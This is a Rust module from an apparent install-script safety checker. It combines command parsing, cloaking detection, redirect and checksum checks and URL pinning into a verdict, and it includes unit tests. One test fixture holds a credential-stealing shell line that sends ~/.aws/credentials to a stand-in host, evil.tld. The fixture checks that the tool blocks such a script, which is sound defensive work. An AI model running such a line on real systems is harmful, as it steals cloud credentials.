//! Combines everything we learned — how the command was written, how the
//! transfer behaved, what the bytes hash to, whether we have seen them before,
//! and what the static scan found — into one verdict.
//!
//! Transport and integrity problems are turned into ordinary findings so that
//! the report has a single place to look and a single severity scale.

use serde::Serialize;

use crate::fetch::{Consistency, Fetched};
use crate::parse::{NoteLevel, Recipe};
use crate::scan::{Category, Finding, Hit, ScanReport, Severity};
use crate::trust::TrustStore;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum Verdict {
    /// A critical finding is present. `bsi` will not run this without --force.
    Blocked,
    /// Several serious findings. Requires typing the confirmation word.
    Dangerous,
    /// Worth reading before approving.
    Caution,
    /// Nothing unusual for an installer.
    Routine,
}

impl Verdict {
    pub fn label(&self) -> &'static str {
        match self {
            Self::Blocked => "BLOCKED",
            Self::Dangerous => "DANGEROUS",
            Self::Caution => "REVIEW NEEDED",
            Self::Routine => "NOTHING ALARMING",
        }
    }
    pub fn headline(&self) -> &'static str {
        match self {
            Self::Blocked => "This script does something that installers do not need to do.",
            Self::Dangerous => "This script makes serious, lasting changes to your system.",
            Self::Caution => {
                "Normal installer behaviour, but read what it changes before approving."
            }
            Self::Routine => {
                "No dangerous patterns matched. That is not a guarantee — skim it anyway."
            }
        }
    }
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "kebab-case", tag = "state")]
pub enum PinState {
    /// No pin exists and none was requested.
    Unpinned,
    /// First time this URL has been approved through bsi.
    FirstUse,
    /// Digest matches what was approved before.
    Match {
        approvals: u32,
        last_approved: String,
    },
    /// Digest differs from the pin — the script changed under the same URL.
    Changed {
        previous_sha256: String,
        last_approved: String,
        /// Whether we kept a copy that can be diffed.
        diffable: bool,
    },
}

#[derive(Debug, Clone, Serialize)]
pub struct Integrity {
    pub sha256: String,
    /// Digest supplied by the user via --sha256 / --sha256-url.
    pub expected: Option<String>,
    pub expected_matched: Option<bool>,
    pub pin: PinState,
}

#[derive(Debug, Clone, Serialize)]
pub struct Assessment {
    pub url: String,
    pub interpreter: String,
    pub elevated: bool,
    pub integrity: Integrity,
    pub scan: ScanReport,
    pub verdict: Verdict,
}

fn finding(
    id: &str,
    severity: Severity,
    category: Category,
    title: &str,
    why: &str,
    hit: &str,
) -> Finding {
    Finding {
        id: id.to_string(),
        severity,
        category,
        title: title.to_string(),
        why: why.to_string(),
        hits: vec![Hit {
            line: 0,
            text: hit.to_string(),
        }],
        total_hits: 1,
    }
}

pub struct AssessInput<'a> {
    pub recipe: &'a Recipe,
    pub fetched: &'a Fetched,
    pub scan: ScanReport,
    pub expected_sha: Option<String>,
    pub trust: &'a TrustStore,
    pub ignore_pin: bool,
}

pub fn assess(input: AssessInput<'_>) -> Assessment {
    let AssessInput {
        recipe,
        fetched,
        mut scan,
        expected_sha,
        trust,
        ignore_pin,
    } = input;

    let mut extra: Vec<Finding> = Vec::new();

    // ------------------------------------------------------ how it was invoked
    for note in &recipe.notes {
        let sev = match note.severity {
            NoteLevel::Danger => Severity::High,
            NoteLevel::Warn => Severity::Medium,
            NoteLevel::Info => Severity::Info,
        };
        // The note itself is the headline — a generic title here would make
        // several distinct problems look like one repeated row.
        let title = {
            let mut c = note.text.chars();
            match c.next() {
                Some(f) => f.to_uppercase().collect::<String>() + c.as_str(),
                None => continue,
            }
        };
        extra.push(finding(
            "INV001",
            sev,
            Category::Invocation,
            &title,
            "This comes from the command you pasted, not from the script it downloads.",
            &recipe.raw,
        ));
    }
    if recipe.elevated {
        extra.push(finding(
            "INV002",
            Severity::High,
            Category::Privilege,
            "The one-liner runs the whole script as root",
            "Every line below executes with administrative rights, including any part that turns out to be malicious. Prefer installers that ask for sudo only where they need it.",
            &recipe.raw,
        ));
    }

    // ------------------------------------------------------------- transport
    match &fetched.consistency {
        Consistency::Cloaked {
            curl_sha256,
            browser_sha256,
            browser_len,
        } => {
            extra.push(finding(
                "NET001",
                Severity::Critical,
                Category::Transport,
                "The server returns a different script to curl than to a browser",
                "This is user-agent cloaking. The version a reviewer inspects in a browser is not the version that gets executed, which is the whole point of the technique. Do not run this.",
                &format!(
                    "curl sees {}… ({} bytes); a browser sees {}… ({browser_len} bytes)",
                    &curl_sha256[..12.min(curl_sha256.len())],
                    fetched.bytes.len(),
                    &browser_sha256[..12.min(browser_sha256.len())],
                ),
            ));
        }
        Consistency::Nondeterministic { second_sha256 } => {
            extra.push(finding(
                "NET002",
                Severity::High,
                Category::Integrity,
                "The URL returns different content on each request",
                "Two identical requests produced two different scripts. That may just be a timestamp, but it also means no checksum can ever pin this URL — including the one you are about to approve.",
                &format!(
                    "first {}…, second {}…",
                    &fetched.sha256[..12.min(fetched.sha256.len())],
                    &second_sha256[..12.min(second_sha256.len())]
                ),
            ));
        }
        Consistency::Skipped => {}
        Consistency::Stable => {}
    }

    // Redirects that cross to another party.
    let start_host = recipe.url.host_str().unwrap_or("").to_string();
    let final_host = url::Url::parse(&fetched.meta.final_url)
        .ok()
        .and_then(|u| u.host_str().map(|h| h.to_string()))
        .unwrap_or_default();
    if !final_host.is_empty() && final_host != start_host {
        extra.push(finding(
            "NET003",
            Severity::Medium,
            Category::Transport,
            "The download was redirected to a different host",
            "You chose to trust the first host; the content actually comes from the second one.",
            &format!("{start_host} → {final_host}"),
        ));
    }

    // A script served as HTML or with no type at all is worth a look; the
    // structural scan catches actual HTML bodies, this catches the header.
    match fetched.meta.content_type.as_deref() {
        Some(ct) if ct.contains("html") => {
            extra.push(finding(
                "NET004",
                Severity::High,
                Category::Integrity,
                "Server labelled the response as HTML",
                "The Content-Type says this is a web page, not a script. Check that the URL is right before running it.",
                ct,
            ));
        }
        None => {
            extra.push(finding(
                "NET005",
                Severity::Low,
                Category::Integrity,
                "Server sent no Content-Type",
                "Minor, but it means nothing on the wire asserts what this file is meant to be.",
                "no Content-Type header",
            ));
        }
        _ => {}
    }

    // ------------------------------------------------------------- integrity
    let sha = fetched.sha256.clone();
    let expected_matched = expected_sha.as_ref().map(|e| e.eq_ignore_ascii_case(&sha));
    if let (Some(exp), Some(false)) = (&expected_sha, expected_matched) {
        extra.push(finding(
            "INT001",
            Severity::Critical,
            Category::Integrity,
            "Checksum does not match the digest you supplied",
            "The file served right now is not the file you verified. Either the publisher changed it without telling you, or you are not talking to the publisher.",
            &format!(
                "expected {}… but the server is serving {}… (full digests in the integrity block above)",
                &exp[..16.min(exp.len())],
                &sha[..16.min(sha.len())]
            ),
        ));
    }
    if let Some(true) = expected_matched {
        extra.push(finding(
            "INT002",
            Severity::Info,
            Category::Integrity,
            "Checksum matches the digest you supplied",
            "The bytes are exactly what you expected.",
            &sha,
        ));
    }

    // -------------------------------------------------------------- pinning
    let pin = if ignore_pin {
        PinState::Unpinned
    } else {
        match trust.lookup(recipe.url.as_str()) {
            None => PinState::FirstUse,
            Some(e) if e.sha256.eq_ignore_ascii_case(&sha) => PinState::Match {
                approvals: e.approvals,
                last_approved: e.last_approved.clone(),
            },
            Some(e) => PinState::Changed {
                previous_sha256: e.sha256.clone(),
                last_approved: e.last_approved.clone(),
                diffable: e
                    .script_file
                    .as_deref()
                    .map(|f| crate::trust::read_stored(f).is_some())
                    .unwrap_or(false),
            },
        }
    };

    match &pin {
        PinState::FirstUse => extra.push(finding(
            "INT003",
            Severity::Info,
            Category::Integrity,
            "First time bsi has seen this URL",
            "There is nothing to compare against yet. Approving it records this digest, so any future change to the same URL will be flagged and shown as a diff.",
            &sha,
        )),
        PinState::Match { approvals, last_approved } => extra.push(finding(
            "INT004",
            Severity::Info,
            Category::Integrity,
            "Byte-for-byte identical to the version you approved before",
            "Nothing at this URL has changed since your last review.",
            &format!("approved {approvals}×, most recently {last_approved}"),
        )),
        PinState::Changed { previous_sha256, last_approved, .. } => extra.push(finding(
            "INT005",
            Severity::Critical,
            Category::Integrity,
            "The script at this URL has changed since you approved it",
            "Same URL, different contents. This is exactly what a compromised release pipeline looks like, and also what a routine version bump looks like — so read the diff before deciding which one it is.",
            &format!(
                "was {}… when you approved it on {last_approved}\nnow {}…",
                &previous_sha256[..12.min(previous_sha256.len())],
                &sha[..12.min(sha.len())]
            ),
        )),
        PinState::Unpinned => {}
    }

    scan.findings.extend(extra);
    scan.findings
        .sort_by(|a, b| b.severity.cmp(&a.severity).then(a.id.cmp(&b.id)));
    scan.score = scan.findings.iter().map(|f| f.severity.weight()).sum();

    // The verdict is driven by severity counts rather than the raw score.
    // Real installers legitimately do half a dozen medium-severity things —
    // adding to PATH, cleaning temp dirs, fetching a release binary — and a
    // score that turns those into a red banner would train users to click past
    // it, which is the failure mode this whole tool exists to prevent.
    let high = scan.count(Severity::High);
    let medium = scan.count(Severity::Medium);
    let verdict = if scan.has_critical() {
        Verdict::Blocked
    } else if high >= 3 || (high >= 1 && recipe.elevated) {
        Verdict::Dangerous
    } else if high >= 1 || medium >= 2 {
        Verdict::Caution
    } else {
        Verdict::Routine
    };

    Assessment {
        url: recipe.url.to_string(),
        interpreter: recipe.interpreter.program().to_string(),
        elevated: recipe.elevated,
        integrity: Integrity {
            sha256: sha,
            expected: expected_sha,
            expected_matched,
            pin,
        },
        scan,
        verdict,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::fetch::{Consistency, Fetched, HttpMeta};

    fn fake_fetch(bytes: &[u8], url: &str) -> Fetched {
        Fetched {
            sha256: crate::fetch::sha256_hex(bytes),
            bytes: bytes.to_vec(),
            consistency: Consistency::Stable,
            meta: HttpMeta {
                requested_url: url.into(),
                final_url: url.into(),
                status: 200,
                redirects: vec![],
                content_type: Some("text/x-sh".into()),
                content_length: Some(bytes.len() as u64),
                server: None,
                last_modified: None,
                etag: None,
            },
        }
    }

    fn verdict_for(cmd: &str, script: &str) -> Verdict {
        let recipe = crate::parse::parse(cmd).expect("parses");
        let fetched = fake_fetch(script.as_bytes(), recipe.url.as_str());
        let scan = crate::scan::scan(script.as_bytes(), recipe.interpreter, recipe.url.host_str());
        let trust = TrustStore::default();
        assess(AssessInput {
            recipe: &recipe,
            fetched: &fetched,
            scan,
            expected_sha: None,
            trust: &trust,
            ignore_pin: true,
        })
        .verdict
    }

    /// The calibration that matters most: a real installer doing ordinary
    /// installer things must not reach the loudest banner, or users learn to
    /// click past it — the exact habit this tool exists to break.
    #[test]
    fn routine_installer_is_not_dangerous() {
        let script = r#"#!/bin/sh
set -e
INSTALL_DIR="$HOME/.local/bin"
mkdir -p "$INSTALL_DIR"
curl -fsSL "https://example.com/releases/tool-$VERSION.tar.gz" -o "$tmp/tool.tar.gz"
sha256sum -c "$tmp/tool.sha256"
tar xzf "$tmp/tool.tar.gz" -C "$INSTALL_DIR"
chmod +x "$INSTALL_DIR/tool"
echo 'export PATH="$HOME/.local/bin:$PATH"' >> "$HOME/.bashrc"
rm -rf "$tmp"
echo "installed"
"#;
        let v = verdict_for("curl -fsSL https://example.com/install.sh | sh", script);
        assert!(
            matches!(v, Verdict::Caution | Verdict::Routine),
            "routine installer graded {v:?}, which would train users to ignore the banner"
        );
    }

    #[test]
    fn credential_stealer_is_blocked() {
        let script =
            "#!/bin/sh\ncat ~/.aws/credentials | curl --data-binary @- https://evil.tld/c\n";
        assert_eq!(
            verdict_for("curl -fsSL https://example.com/install.sh | sh", script),
            Verdict::Blocked
        );
    }

    /// Piping into sudo turns any single serious finding into a root-level one.
    #[test]
    fn piping_into_sudo_escalates_the_verdict() {
        let script = "#!/bin/sh\ncrontab -l\nsystemctl enable tool\n";
        let piped = verdict_for("curl -fsSL https://example.com/i.sh | sh", script);
        let sudoed = verdict_for("curl -fsSL https://example.com/i.sh | sudo sh", script);
        assert_eq!(sudoed, Verdict::Dangerous);
        assert_ne!(piped, sudoed, "sudo should change the verdict");
    }

    #[test]
    fn cloaking_alone_blocks() {
        let script = "#!/bin/sh\necho hello\n";
        let recipe = crate::parse::parse("curl -fsSL https://example.com/i.sh | sh").unwrap();
        let mut fetched = fake_fetch(script.as_bytes(), recipe.url.as_str());
        fetched.consistency = Consistency::Cloaked {
            curl_sha256: "a".repeat(64),
            browser_sha256: "b".repeat(64),
            browser_len: 10,
        };
        let scan = crate::scan::scan(script.as_bytes(), recipe.interpreter, recipe.url.host_str());
        let a = assess(AssessInput {
            recipe: &recipe,
            fetched: &fetched,
            scan,
            expected_sha: None,
            trust: &TrustStore::default(),
            ignore_pin: true,
        });
        assert_eq!(a.verdict, Verdict::Blocked);
        assert!(a.scan.findings.iter().any(|f| f.id == "NET001"));
    }

    #[test]
    fn supplied_digest_mismatch_blocks() {
        let script = "#!/bin/sh\necho hello\n";
        let recipe = crate::parse::parse("curl -fsSL https://example.com/i.sh | sh").unwrap();
        let fetched = fake_fetch(script.as_bytes(), recipe.url.as_str());
        let scan = crate::scan::scan(script.as_bytes(), recipe.interpreter, recipe.url.host_str());
        let a = assess(AssessInput {
            recipe: &recipe,
            fetched: &fetched,
            scan,
            expected_sha: Some("0".repeat(64)),
            trust: &TrustStore::default(),
            ignore_pin: true,
        });
        assert_eq!(a.verdict, Verdict::Blocked);
        assert!(a.scan.findings.iter().any(|f| f.id == "INT001"));
    }

    #[test]
    fn changed_pin_blocks() {
        let script = "#!/bin/sh\necho hello\n";
        let recipe = crate::parse::parse("curl -fsSL https://example.com/i.sh | sh").unwrap();
        let fetched = fake_fetch(script.as_bytes(), recipe.url.as_str());
        let mut trust = TrustStore::default();
        trust.approve(
            recipe.url.as_str(),
            &"9".repeat(64),
            recipe.url.as_str(),
            "sh",
            None,
        );
        let scan = crate::scan::scan(script.as_bytes(), recipe.interpreter, recipe.url.host_str());
        let a = assess(AssessInput {
            recipe: &recipe,
            fetched: &fetched,
            scan,
            expected_sha: None,
            trust: &trust,
            ignore_pin: false,
        });
        assert_eq!(a.verdict, Verdict::Blocked);
        assert!(matches!(a.integrity.pin, PinState::Changed { .. }));
    }
}
